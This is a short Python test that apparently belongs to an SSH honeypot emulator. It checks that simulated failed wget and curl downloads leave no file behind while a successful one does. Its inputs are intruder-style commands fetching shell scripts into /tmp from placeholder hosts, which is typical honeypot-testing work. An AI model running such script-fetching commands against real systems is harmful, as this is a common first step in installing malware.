"""A download is a file only when the transfer worked."""

FAILED = {
    "wget http:///w.sh": "wget: invalid URL\nUsage: wget [OPTION]... [URL]...\n",
    "wget http://nonexistent.invalid/a.sh":
        "Resolving nonexistent.invalid (nonexistent.invalid)... failed: "
        "Temporary failure in name resolution.\n"
        "wget: unable to resolve host address 'nonexistent.invalid'\n",
    "wget http://203.0.113.50/gone.sh":
        "HTTP request sent, awaiting response... 404 Not Found\n"
        "2026-06-01 12:00:00 ERROR 404: Not Found.\n",
    "curl -O http://nonexistent.invalid/b.sh":
        "curl: (6) Could not resolve host: nonexistent.invalid\n",
}


def test_failed_downloads_leave_no_file(new_session):
    s = new_session()
    s.cowrie.replies.update(FAILED)
    s.cowrie.replies["wget http://203.0.113.50/ok.sh"] = (
        "Saving to: 'ok.sh'\n\nok.sh  100%[===>]  1.2K  --.-KB/s  in 0s\n\n"
        "2026-06-01 12:00:00 (12 MB/s) - 'ok.sh' saved [1234/1234]\n")
    s.run("cd /tmp")
    for cmd in FAILED:
        s.run(cmd)
    s.run("wget http://203.0.113.50/ok.sh")
    files = set(s.run("ls /tmp").split())
    assert "ok.sh" in files
    assert not files & {"w.sh", "a.sh", "gone.sh", "b.sh"}
